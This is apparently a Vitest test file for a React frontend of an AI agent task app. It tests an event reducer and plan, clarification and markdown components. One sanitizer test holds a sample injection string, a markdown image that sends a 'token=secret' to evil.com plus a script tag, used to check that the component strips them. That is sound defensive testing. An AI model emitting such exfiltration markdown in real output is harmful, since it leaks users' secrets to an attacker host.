import { fireEvent, render, screen } from "@testing-library/react";
import { describe, expect, it, vi } from "vitest";
import type { EventEnvelope } from "../../api/types";
import { createInitialTaskViewState, taskEventsReducer } from "../../realtime/reducer";
import { ClarificationCard } from "../ClarificationCard";
import { PlanPanel } from "../PlanPanel";
import { SanitizedMarkdown } from "../SanitizedMarkdown";

function env(seq: number, type: string, payload: Record<string, unknown>): EventEnvelope {
  return { v: 1, seq, type, ts: "2026-12-20T00:00:00Z", payload };
}

describe("Phase 4 & 5 frontend reducers and components", () => {
  it("folds plan, clarification, user_note, research, and browser events", () => {
    let state = createInitialTaskViewState("t1");
    const stream: EventEnvelope[] = [
      env(1, "route_decided", { intent: "research", confidence: 0.9, rationale: "Web lookup" }),
      env(2, "plan_created", {
        version: 1,
        created_by: "planner",
        steps: [
          {
            id: "s1",
            title: "Search docs",
            description: "Run research",
            kind: "research",
            acceptance_criteria: [],
            depends_on: [],
            complexity: "low",
            status: "pending",
          },
        ],
      }),
      env(3, "step_started", { plan_step_id: "s1", title: "Search docs", kind: "research" }),
      env(4, "user_note_queued", { note_id: "n1", content: "Check v2" }),
      env(5, "user_note_delivered", { note_id: "n1", content: "Check v2" }),
      env(6, "search_results", { query: "fastapi", provider: "fake", result_count: 3 }),
      env(7, "sources_updated", { count: 2 }),
      env(0, "browser_frame", { session_id: "bs1", url: "https://example.com", image_b64: "AAA" }),
      env(8, "step_finished", { plan_step_id: "s1", status: "done" }),
    ];
    for (const e of stream) {
      state = taskEventsReducer(state, { type: "event", envelope: e });
    }
    expect(state.route?.intent).toBe("research");
    expect(state.planSteps[0].status).toBe("done");
    expect(state.userNotes[0].status).toBe("delivered");
    expect(state.sourcesCount).toBe(2);
    expect(state.browser.latestFrameB64).toBe("AAA");
  });

  it("SanitizedMarkdown blocks remote images and adds noopener noreferrer", () => {
    const md =
      "Read [docs](https://example.com) and ![exfil](https://evil.com/leak?token=secret) <script>alert(1)</script>";
    const { container } = render(<SanitizedMarkdown content={md} />);
    expect(container.querySelectorAll("img")).toHaveLength(0);
    expect(container.querySelectorAll("script")).toHaveLength(0);
    const link = container.querySelector("a");
    expect(link).toHaveAttribute("rel", "noopener noreferrer");
  });

  it("PlanPanel renders editor controls in awaitingApproval mode", () => {
    render(
      <PlanPanel
        taskId="t1"
        planVersion={1}
        planHistory={[]}
        awaitingApproval={true}
        activeStepId={null}
        steps={[
          {
            id: "s1",
            title: "Build",
            description: "Write code",
            kind: "implement",
            acceptance_criteria: ["passes"],
            depends_on: [],
            complexity: "low",
            status: "pending",
          },
        ]}
      />,
    );
    expect(screen.getByText("Plan Review Required")).toBeInTheDocument();
    expect(screen.getByRole("button", { name: /save & approve/i })).toBeInTheDocument();
  });

  it("ClarificationCard submits quick-reply option", () => {
    const onAnswer = vi.fn().mockResolvedValue(undefined);
    render(
      <ClarificationCard
        clarification={{
          id: "c1",
          task_id: "t1",
          question: "Which framework?",
          options_json: ["FastAPI", "Flask"],
          status: "pending",
        }}
        onAnswer={onAnswer}
      />,
    );
    fireEvent.click(screen.getByRole("button", { name: "FastAPI" }));
    expect(onAnswer).toHaveBeenCalledWith("FastAPI");
  });
});
